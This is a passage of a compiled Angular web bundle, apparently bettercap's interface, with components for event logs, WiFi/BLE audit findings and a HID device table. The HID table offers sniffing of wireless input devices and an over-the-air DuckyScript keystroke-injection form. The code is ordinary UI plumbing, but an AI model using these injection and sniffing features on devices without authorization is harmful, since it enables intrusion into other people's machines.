module.exports = "\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvZXZlbnQvZXZlbnQuY29tcG9uZW50LnNjc3MifQ== */"

/***/ }),

/***/ "./src/app/components/event/event.component.ts":
/*!*****************************************************!*\
  !*** ./src/app/components/event/event.component.ts ***!
  \*****************************************************/
/*! exports provided: EventComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "EventComponent", function() { return EventComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var EventComponent = /** @class */ (function () {
    function EventComponent() {
        this.logLevels = [
            "DEBUG",
            "INFO",
            "IMPORTANT",
            "WARNING",
            "ERROR",
            "FATAL"
        ];
    }
    Object.defineProperty(EventComponent.prototype, "data", {
        get: function () {
            return this.event.data;
        },
        enumerable: true,
        configurable: true
    });
    EventComponent.prototype.logLevel = function (level) {
        return this.logLevels[level];
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])(),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Object)
    ], EventComponent.prototype, "event", void 0);
    EventComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'event-data',
            template: __webpack_require__(/*! ./event.component.html */ "./src/app/components/event/event.component.html"),
            styles: [__webpack_require__(/*! ./event.component.scss */ "./src/app/components/event/event.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], EventComponent);
    return EventComponent;
}());



/***/ }),

/***/ "./src/app/components/events-table/events-table.component.html":
/*!*********************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.html ***!
  \*********************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div *ngIf=\"ignored.length > 0\">\r\n  <table class=\"table table-sm table-dark\" style=\"margin-bottom: 5px\">\r\n    <tbody>\r\n      <tr>\r\n        <td width=\"1%\" class=\"nowrap\">\r\n          Muted\r\n        </td>\r\n        <td>\r\n          <button \r\n           *ngFor=\"let name of ignored\"\r\n           class=\"btn btn-sm btn-event btn-{{ btnFor(name) }}\"\r\n           style=\"margin-left: 5px\"\r\n           (click)=\"api.cmd('events.include ' + name)\"\r\n           ngbTooltip=\"Click to unmute this type of events.\"\r\n           >\r\n         {{ name }}\r\n          </button>\r\n\r\n          <button \r\n            *ngIf=\"ignored.length > 1\"\r\n            class=\"btn btn-sm btn-danger btn-action btn-event\"\r\n           style=\"margin-left: 10px\"\r\n            ngbTooltip=\"Clear the muted events list.\"\r\n            placement=\"right\"\r\n            (click)=\"api.cmd('events.filters.clear')\"\r\n            >\r\n            clear\r\n          </button>\r\n        </td>\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div class=\"table-responsive\">\r\n  <table class=\"table table-sm table-dark\">\r\n    <thead>\r\n      <tr>\r\n        <th width=\"1%\" sortable-column=\"time\" sort-type=\"time\" sort-direction=\"desc\">Time</th>\r\n        <th width=\"1%\" sortable-column=\"tag\">Type</th>\r\n        <th></th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n\r\n      <tr *ngIf=\"events.length == 0\">\r\n        <td colspan=\"3\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <tr *ngFor=\"let event of events | search: omnibar.query\">\r\n        <td class=\"nowrap\">{{ event.time | date: 'short' }}</td>\r\n        <td>\r\n          <button \r\n            class=\"btn btn-sm btn-event btn-{{ btnFor(event.tag) }}\"\r\n            (click)=\"api.cmd('events.ignore ' + event.tag)\"\r\n            ngbTooltip=\"Click to mute this type of events.\"\r\n            placement=\"right\"\r\n          >\r\n            {{ event.tag }}\r\n          </button>\r\n        </td>\r\n        <td (click)=\"showEvent(event)\" style=\"cursor: pointer\">\r\n          <event-data [event]=\"event\"></event-data>\r\n        </td>\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div id=\"eventModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"eventModalTitle\" [ngModel]=\"curEvent\" name=\"fieldName\" ngDefaultControl>\r\n  <div class=\"modal-dialog modal-lg\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n\r\n      <div class=\"modal-body\" style=\"padding:0\">\r\n        &nbsp;\r\n        <span class=\"badge badge-{{ btnFor(curEvent.tag) }}\">{{ curEvent.tag }}</span>\r\n        &nbsp;\r\n        <small>{{ curEvent.time | date: 'long' }}</small>\r\n  \r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\" style=\"margin-right:5px\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n\r\n\r\n        <pre><code [highlight]=\"curEventData()\" class=\"json\"></code></pre>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/events-table/events-table.component.scss":
/*!*********************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.scss ***!
  \*********************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "button.btn-event {\n  font-size: 0.8rem;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9ldmVudHMtdGFibGUvRDpcXGJldHRlcmNhcFxcbW9kdWxlc1xcdWlcXHdlYi1zcmMvc3JjXFxhcHBcXGNvbXBvbmVudHNcXGV2ZW50cy10YWJsZVxcZXZlbnRzLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2V2ZW50cy10YWJsZS9ldmVudHMtdGFibGUuY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDRSxpQkFBQTtFQUNBLHVCQUFBO0VBQ0EsY0FBQTtFQUNBLHFCQUFBO0FDQ0YiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2V2ZW50cy10YWJsZS9ldmVudHMtdGFibGUuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyJidXR0b24uYnRuLWV2ZW50IHtcclxuICBmb250LXNpemU6IDAuOHJlbTtcclxuICBwYWRkaW5nOiAwLjA1cmVtIDAuM3JlbTtcclxuICBsaW5lLWhlaWdodDogMTtcclxuICBib3JkZXItcmFkaXVzOiAwLjFyZW07XHJcbn1cclxuLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2Jhc2U2NCxleUoyWlhKemFXOXVJam96TENKemIzVnlZMlZ6SWpwYklpOVZjMlZ5Y3k5bGRtbHNjMjlqYTJWMEwwSmhhR0Z0ZFhRdlRHRmlMMkpsZEhSbGNtTmhjQzkxYVM5emNtTXZZWEJ3TDJOdmJYQnZibVZ1ZEhNdlpYWmxiblJ6TFhSaFlteGxMMlYyWlc1MGN5MTBZV0pzWlM1amIyMXdiMjVsYm5RdWMyTnpjeUlzSW5OeVl5OWhjSEF2WTI5dGNHOXVaVzUwY3k5bGRtVnVkSE10ZEdGaWJHVXZaWFpsYm5SekxYUmhZbXhsTG1OdmJYQnZibVZ1ZEM1elkzTnpJbDBzSW01aGJXVnpJanBiWFN3aWJXRndjR2x1WjNNaU9pSkJRVUZCTzBWQlEwa3NhVUpCUVVFN1JVRkRRU3gxUWtGQlFUdEZRVU5CTEdOQlFVRTdSVUZEUVN4eFFrRkJRVHRCUTBOS0lpd2labWxzWlNJNkluTnlZeTloY0hBdlkyOXRjRzl1Wlc1MGN5OWxkbVZ1ZEhNdGRHRmliR1V2WlhabGJuUnpMWFJoWW14bExtTnZiWEJ2Ym1WdWRDNXpZM056SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaVluVjBkRzl1TG1KMGJpMWxkbVZ1ZENCN1hHNGdJQ0FnWm05dWRDMXphWHBsT2lBdU9ISmxiVHRjYmlBZ0lDQndZV1JrYVc1bk9pQXVNRFZ5WlcwZ0xqTnlaVzA3WEc0Z0lDQWdiR2x1WlMxb1pXbG5hSFE2SURFdU1EdGNiaUFnSUNCaWIzSmtaWEl0Y21Ga2FYVnpPaUF1TVhKbGJUdGNibjFjYmlJc0ltSjFkSFJ2Ymk1aWRHNHRaWFpsYm5RZ2UxeHVJQ0JtYjI1MExYTnBlbVU2SURBdU9ISmxiVHRjYmlBZ2NHRmtaR2x1WnpvZ01DNHdOWEpsYlNBd0xqTnlaVzA3WEc0Z0lHeHBibVV0YUdWcFoyaDBPaUF4TzF4dUlDQmliM0prWlhJdGNtRmthWFZ6T2lBd0xqRnlaVzA3WEc1OUlsMTkgKi8iLCJidXR0b24uYnRuLWV2ZW50IHtcbiAgZm9udC1zaXplOiAwLjhyZW07XG4gIHBhZGRpbmc6IDAuMDVyZW0gMC4zcmVtO1xuICBsaW5lLWhlaWdodDogMTtcbiAgYm9yZGVyLXJhZGl1czogMC4xcmVtO1xufVxuXG4iXX0= */"

/***/ }),

/***/ "./src/app/components/events-table/events-table.component.ts":
/*!*******************************************************************!*\
  !*** ./src/app/components/events-table/events-table.component.ts ***!
  \*******************************************************************/
/*! exports provided: EventsTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "EventsTableComponent", function() { return EventsTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");





var EventsTableComponent = /** @class */ (function () {
    function EventsTableComponent(api, sortService, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.events = [];
        this.ignored = [];
        this.modEnabled = false;
        this.query = '';
        this.subscriptions = [];
        this.curEvent = null;
        this.sort = { field: 'time', direction: 'asc', type: '' };
        this.update(this.api.events);
    }
    EventsTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewEvents.subscribe(function (events) {
                _this.update(events);
            }),
            this.sortService.onSort.subscribe(function (event) {
                _this.sort = event;
                _this.sortService.sort(_this.events, event);
            })
        ];
    };
    EventsTableComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    EventsTableComponent.prototype.update = function (events) {
        var mod = this.api.module('events.stream');
        this.modEnabled = mod.running;
        this.ignored = mod.state.ignoring.sort();
        this.events = events;
        this.sortService.sort(this.events, this.sort);
    };
    EventsTableComponent.prototype.btnFor = function (tag) {
        if (tag == 'wifi.client.handshake')
            return 'danger';
        tag = tag.split('.')[0];
        switch (tag) {
            case 'wifi': return 'success';
            case 'endpoint': return 'secondary';
            case 'ble': return 'primary';
            case 'hid': return 'warning';
            default: return 'dark';
        }
    };
    EventsTableComponent.prototype.showEvent = function (event) {
        this.curEvent = event;
        $('#eventModal').modal('show');
    };
    EventsTableComponent.prototype.curEventData = function () {
        if (this.curEvent) {
            return JSON.stringify(this.curEvent.data, null, 2);
        }
        return '';
    };
    EventsTableComponent.prototype.clear = function () {
        this.api.clearEvents();
        this.events = [];
    };
    EventsTableComponent.prototype.toggleModule = function () {
        var toggle = this.api.module('events.stream').running ? 'off' : 'on';
        var enabled = toggle == 'on' ? true : false;
        this.api.cmd("events.stream " + toggle);
        this.modEnabled = enabled;
    };
    EventsTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-events-table',
            template: __webpack_require__(/*! ./events-table.component.html */ "./src/app/components/events-table/events-table.component.html"),
            styles: [__webpack_require__(/*! ./events-table.component.scss */ "./src/app/components/events-table/events-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_3__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"]])
    ], EventsTableComponent);
    return EventsTableComponent;
}());



/***/ }),

/***/ "./src/app/components/findings-table/findings-table.component.html":
/*!*************************************************************************!*\
  !*** ./src/app/components/findings-table/findings-table.component.html ***!
  \*************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"container-fluid findings-page\">\n  <div class=\"row\">\n    <div class=\"col-12\">\n      <div class=\"card bg-dark text-light shadow-sm filter-card\">\n        <div class=\"card-body\">\n          <div class=\"btn-toolbar mb-3\">\n            <button class=\"btn btn-sm btn-warning mr-2 mb-2\" (click)=\"run('wifi.audit on')\">\n              <i class=\"fas fa-wifi\"></i> Run WiFi Audit\n            </button>\n            <button class=\"btn btn-sm btn-warning mr-2 mb-2\" (click)=\"run('ble.audit on')\">\n              <i class=\"fab fa-bluetooth-b\"></i> Run BLE Audit\n            </button>\n            <button class=\"btn btn-sm btn-secondary mr-2 mb-2\" (click)=\"run('wifi.audit clear')\">\n              <i class=\"fas fa-eraser\"></i> Clear WiFi\n            </button>\n            <button class=\"btn btn-sm btn-secondary mb-2\" (click)=\"run('ble.audit clear')\">\n              <i class=\"fas fa-eraser\"></i> Clear BLE\n            </button>\n          </div>\n\n          <div class=\"row\">\n            <div class=\"col-md-3\">\n              <label>Severity</label>\n              <select class=\"form-control form-control-sm\" [(ngModel)]=\"severity\">\n                <option value=\"all\">All</option>\n                <option value=\"high\">High</option>\n                <option value=\"medium\">Medium</option>\n                <option value=\"low\">Low</option>\n              </select>\n            </div>\n            <div class=\"col-md-3\">\n              <label>Source</label>\n              <select class=\"form-control form-control-sm\" [(ngModel)]=\"source\">\n                <option value=\"all\">All</option>\n                <option value=\"wifi\">WiFi</option>\n                <option value=\"ble\">BLE</option>\n              </select>\n            </div>\n            <div class=\"col-md-3 d-flex align-items-end\">\n              <div class=\"form-check mb-2\">\n                <input class=\"form-check-input\" type=\"checkbox\" id=\"geotaggedOnly\" [(ngModel)]=\"geotaggedOnly\">\n                <label class=\"form-check-label\" for=\"geotaggedOnly\">\n                  Geotagged only\n                </label>\n              </div>\n            </div>\n            <div class=\"col-md-3 d-flex align-items-end justify-content-md-end text-muted\">\n              {{ filteredFindings().length }} visible findings\n            </div>\n          </div>\n        </div>\n      </div>\n    </div>\n  </div>\n\n  <div class=\"row mt-3\">\n    <div class=\"col-12\">\n      <table class=\"table table-dark table-sm table-striped\">\n        <thead>\n          <tr>\n            <th>Severity</th>\n            <th>Source</th>\n            <th>Subject</th>\n            <th>Kind</th>\n            <th>Summary</th>\n            <th>Location</th>\n            <th>Count</th>\n          </tr>\n        </thead>\n        <tbody>\n          <tr *ngFor=\"let finding of filteredFindings()\">\n            <td>\n              <span class=\"badge\"\n                [class.badge-danger]=\"finding.severity === 'high'\"\n                [class.badge-warning]=\"finding.severity === 'medium'\"\n                [class.badge-secondary]=\"finding.severity === 'low'\">\n                {{ finding.severity }}\n              </span>\n            </td>\n            <td>{{ finding.source }}</td>\n            <td>{{ finding.subject }}</td>\n            <td>{{ finding.kind }}</td>\n            <td>\n              <div>{{ finding.summary }}</div>\n              <div class=\"text-muted details\" *ngIf=\"finding.details\">{{ finding.details }}</div>\n            </td>\n            <td>\n              <span *ngIf=\"finding.location\">{{ finding.location.latitude }}, {{ finding.location.longitude }}</span>\n              <span *ngIf=\"!finding.location\" class=\"text-muted\">-</span>\n            </td>\n            <td>{{ finding.count }}</td>\n          </tr>\n          <tr *ngIf=\"filteredFindings().length === 0\">\n            <td colspan=\"7\" class=\"text-muted\">No findings match the current filters.</td>\n          </tr>\n        </tbody>\n      </table>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/findings-table/findings-table.component.scss":
/*!*************************************************************************!*\
  !*** ./src/app/components/findings-table/findings-table.component.scss ***!
  \*************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".findings-page .filter-card {\n  border: 1px solid rgba(255, 255, 255, 0.08);\n}\n\n.findings-page .details {\n  font-size: 0.85rem;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9maW5kaW5ncy10YWJsZS9EOlxcYmV0dGVyY2FwXFxtb2R1bGVzXFx1aVxcd2ViLXNyYy9zcmNcXGFwcFxcY29tcG9uZW50c1xcZmluZGluZ3MtdGFibGVcXGZpbmRpbmdzLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2ZpbmRpbmdzLXRhYmxlL2ZpbmRpbmdzLXRhYmxlLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0UsMkNBQUE7QUNDRjs7QURFQTtFQUNFLGtCQUFBO0FDQ0YiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2ZpbmRpbmdzLXRhYmxlL2ZpbmRpbmdzLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiLmZpbmRpbmdzLXBhZ2UgLmZpbHRlci1jYXJkIHtcbiAgYm9yZGVyOiAxcHggc29saWQgcmdiYSgyNTUsIDI1NSwgMjU1LCAwLjA4KTtcbn1cblxuLmZpbmRpbmdzLXBhZ2UgLmRldGFpbHMge1xuICBmb250LXNpemU6IDAuODVyZW07XG59XG4iLCIuZmluZGluZ3MtcGFnZSAuZmlsdGVyLWNhcmQge1xuICBib3JkZXI6IDFweCBzb2xpZCByZ2JhKDI1NSwgMjU1LCAyNTUsIDAuMDgpO1xufVxuXG4uZmluZGluZ3MtcGFnZSAuZGV0YWlscyB7XG4gIGZvbnQtc2l6ZTogMC44NXJlbTtcbn0iXX0= */"

/***/ }),

/***/ "./src/app/components/findings-table/findings-table.component.ts":
/*!***********************************************************************!*\
  !*** ./src/app/components/findings-table/findings-table.component.ts ***!
  \***********************************************************************/
/*! exports provided: FindingsTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "FindingsTableComponent", function() { return FindingsTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");




var FindingsTableComponent = /** @class */ (function () {
    function FindingsTableComponent(api, omnibar) {
        this.api = api;
        this.omnibar = omnibar;
        this.findings = [];
        this.severity = 'all';
        this.source = 'all';
        this.geotaggedOnly = false;
        this.update(this.api.session);
    }
    FindingsTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscription = this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    FindingsTableComponent.prototype.ngOnDestroy = function () {
        if (this.subscription) {
            this.subscription.unsubscribe();
        }
    };
    FindingsTableComponent.prototype.run = function (command) {
        this.api.cmd(command);
    };
    FindingsTableComponent.prototype.filteredFindings = function () {
        var _this = this;
        return this.findings.filter(function (item) {
            if (_this.severity !== 'all' && item.severity !== _this.severity) {
                return false;
            }
            if (_this.source !== 'all' && item.source !== _this.source) {
                return false;
            }
            if (_this.geotaggedOnly && !item.location) {
                return false;
            }
            return true;
        });
    };
    FindingsTableComponent.prototype.update = function (session) {
        var source = session && session.findings;
        if (source && Array.isArray(source.items)) {
            this.findings = source.items;
            return;
        }
        if (Array.isArray(source)) {
            this.findings = source;
            return;
        }
        this.findings = [];
    };
    FindingsTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-findings-table',
            template: __webpack_require__(/*! ./findings-table.component.html */ "./src/app/components/findings-table/findings-table.component.html"),
            styles: [__webpack_require__(/*! ./findings-table.component.scss */ "./src/app/components/findings-table/findings-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__["OmniBarService"]])
    ], FindingsTableComponent);
    return FindingsTableComponent;
}());



/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\r\n  <table class=\"table table-dark table-sm\">\r\n    <thead>\r\n      <tr>\r\n        <th width=\"1%\" sortable-column=\"address\" sort-direction=\"asc\">Address</th>\r\n        <th sortable-column=\"type\">Type</th>\r\n        <th width=\"1%\" sortable-column=\"payloads\">Data</th>\r\n        <th width=\"1%\" sortable-column=\"channels\">Channels</th>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n\r\n      <tr *ngIf=\"devices.length == 0\">\r\n        <td colspan=\"4\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <tr *ngFor=\"let device of devices | search: omnibar.query\" [class.alive]=\"device | alive:5000\">\r\n        <td class=\"nowrap\">\r\n          <span *ngIf=\"state.sniffing == device.address\">\r\n            {{ device.address | uppercase }}\r\n\r\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px; cursor: pointer\">\r\n              {{ device.alias }}\r\n            </span>\r\n\r\n            <span class=\"badge badge-pill badge-warning\" style=\"margin-left: 5px\">\r\n              <span class=\"spinner-border spinner-border-sm\" style=\"font-size:.7rem\" role=\"status\" aria-hidden=\"true\"></span>\r\n              <span *ngIf=\"state.injecting\">\r\n                injecting ...\r\n              </span>\r\n              <span *ngIf=\"!state.injecting\">\r\n                sniffing ...\r\n                <a style=\"cursor: pointer\" (click)=\"api.cmd('hid.sniff clear')\" ngbTooltip=\"Stop sniffing\">\r\n                  <i class=\"fas fa-stop\"></i> \r\n                </a>\r\n              </span>\r\n            </span>\r\n          </span>\r\n\r\n          <div *ngIf=\"state.sniffing != device.address\" ngbDropdown [open]=\"visibleMenu == device.address\">\r\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == device.address ? null : device.address)\">\r\n              {{ device.address | uppercase }}\r\n            </button>\r\n            <div ngbDropdownMenu class=\"menu-dropdown\">\r\n              <ul>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; clipboard.copy(device.address.toUpperCase())\">Copy</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; api.cmd('hid.sniff ' + device.address);\">Sniff</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; showInjectModal(device);\">Inject Script</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; setAlias(device)\">Set Alias</a>\r\n                </li>\r\n              </ul>\r\n            </div>\r\n\r\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"margin-left:5px; cursor: pointer\">\r\n              {{ device.alias }}\r\n            </span>\r\n          </div>\r\n        </td>\r\n        <td [class.empty]=\"!device.type\">\r\n          {{ device.type ? device.type : 'unknown'}}\r\n        </td>\r\n        <td [class.empty]=\"device.payloads_size == 0\" class=\"nowrap\">\r\n          <span *ngIf=\"device.payloads_size == 0\">0</span>\r\n\r\n          <div ngbDropdown *ngIf=\"device.payloads_size > 0\">\r\n            <button  \r\n             class=\"btn btn-sm badge badge-warning btn-action drop-small\"\r\n             ngbTooltip=\"Show payloads for this device.\"\r\n             (click)=\"showPayloadsModal(device)\">\r\n              {{ device.payloads_size | size }}\r\n              <i class=\"fas fa-eye\"></i>\r\n            </button>\r\n          </div>\r\n\r\n        </td>\r\n        <td class=\"nowrap\">{{ device.channels.join(', ') }}</td>\r\n        <td class=\"nowrap time\">{{ device.last_seen | date: 'HH:mm:ss' }}</td>\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div id=\"injectModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"injectModalTitle\" [ngModel]=\"injDev\" name=\"fieldName\" ngDefaultControl>\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\" id=\"injectModalTitle\">\r\n          <h6>Over-the-Air DuckyScript Injection</h6>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doInjection()\" name=\"injForm\">\r\n          <div *ngFor=\"let token of injDev.tokens\" class=\"form-group\">\r\n            <label for=\"tok{{ token.id }}\">\r\n              {{ token.label }}\r\n              <a *ngIf=\"token.id == 'DATA'\" ngbTooltip=\"Open DuckyScript reference documentation.\" href=\"https://github.com/hak5darren/USB-Rubber-Ducky/wiki/Duckyscript\" target=\"_blank\">\r\n                <i class=\"fas fa-question-circle\"></i>\r\n              </a>\r\n            </label>\r\n            <ng-container [ngSwitch]=\"token.id\">\r\n              <select *ngSwitchCase=\"'LAYOUT'\" class=\"form-control param-input\" id=\"tok{{ token.id }}\" name=\"tok{{ token.id }}\">\r\n                <option *ngFor=\"let l of state.layouts\" value=\"{{ l }}\" [selected]=\"l == 'US'\">{{ l }}</option>\r\n              </select>\r\n\r\n              <textarea \r\n                *ngSwitchCase=\"'DATA'\" \r\n                rows=\"10\" \r\n                id=\"tok{{ token.id }}\" \r\n                name=\"tok{{ token.id }}\" \r\n                class=\"form-control param-input\" \r\n                style=\"font-size:.8rem\" required>{{ token.value }}</textarea>\r\n\r\n              <input *ngSwitchDefault type=\"text\" id=\"tok{{ token.id }}\" name=\"tok{{ token.id }}\" class=\"form-control param-input\" value=\"{{ token.value }}\" required>\r\n            </ng-container>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" name=\"injBtn\" class=\"btn btn-sm btn-warning\">\r\n              <i class=\"fas fa-play\"></i> Run\r\n            </button> \r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"payloadsModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"payloadsModalTitle\" [ngModel]=\"curDev\" name=\"fieldName\" ngDefaultControl>\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\" id=\"payloadsModalTitle\">\r\n          <h5>Last {{ curDev.payloads.length }} payloads of {{ curDev.payloads_size | size }}</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\" style=\"max-height:600px; overflow-y: scroll\">\r\n        <span *ngFor=\"let p of curDev.payloads\" class=\"payload\">\r\n          {{ p.split(' ').splice(1).join(' ') }}<br/>\r\n        </span>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"inputModalTitle\"></h5>\r\n        </div>\r\n        <button type=\"button\" 